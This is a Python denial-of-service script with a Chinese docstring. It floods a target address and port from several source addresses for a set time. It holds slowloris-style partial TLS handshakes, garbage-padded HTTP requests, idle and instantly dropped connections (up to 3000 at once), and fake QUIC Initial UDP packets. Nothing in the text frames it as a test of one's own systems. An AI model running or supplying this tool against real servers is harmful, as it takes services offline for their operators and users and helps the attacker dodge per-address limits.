"""猛连帮忙连接的那一台：flood.py <地址> <端口> <秒> <来源地址…>
每个来源轮流：连上不说话、说一半、说胡话、刚连上就走；同时往 UDP 端口发看着像 QUIC 的包。"""

import asyncio
import os
import socket
import sys
import time

target, port, seconds, sources = sys.argv[1], int(sys.argv[2]), float(sys.argv[3]), sys.argv[4:]
end = time.monotonic() + seconds
count = {"连上": 0, "没连上": 0, "UDP": 0}


async def one(source, how):
    try:
        opening = asyncio.open_connection(target, port, local_addr=(source, 0))
        reader, writer = await asyncio.wait_for(opening, 3)
    except (OSError, asyncio.TimeoutError):
        count["没连上"] += 1
        return
    count["连上"] += 1
    try:
        if how == 1:
            # 一个很长的 ClientHello 的开头，之后一个字节一个字节地挤
            writer.write(b"\x16\x03\x01\x40\x00\x01\x00\x3f\xfc\x03\x03")
            while time.monotonic() < end:
                writer.write(b"\0")
                await writer.drain()
                await asyncio.sleep(1)
        elif how == 2:
            writer.write(b"GET / HTTP/1.1\r\n\r\n" + os.urandom(4000))
        if how != 3:
            await asyncio.wait_for(reader.read(), max(0.1, end - time.monotonic()))
    except (OSError, asyncio.TimeoutError):
        pass
    writer.close()


async def main():
    udp = []
    for s in sources[:8]:
        u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        u.setblocking(False)
        u.bind((s, 0))
        udp.append(u)
    tasks, n = set(), 0
    while time.monotonic() < end:
        for _ in range(20):
            if len(tasks) < 3000:
                t = asyncio.create_task(one(sources[n % len(sources)], n // len(sources) % 4))
                tasks.add(t)
                t.add_done_callback(tasks.discard)
                n += 1
        for u in udp:
            # 长包头、第 1 版、Initial
            packet = b"\xc3\0\0\0\1\x08" + os.urandom(8) + b"\0\0\x44\xd0" + os.urandom(1190)
            try:
                u.sendto(packet, (target, port))
                count["UDP"] += 1
            except OSError:
                pass
        await asyncio.sleep(0.02)
    for t in tasks:
        t.cancel()
    print("猛连：" + "，".join(f"{k} {v}" for k, v in count.items()))


asyncio.run(main())
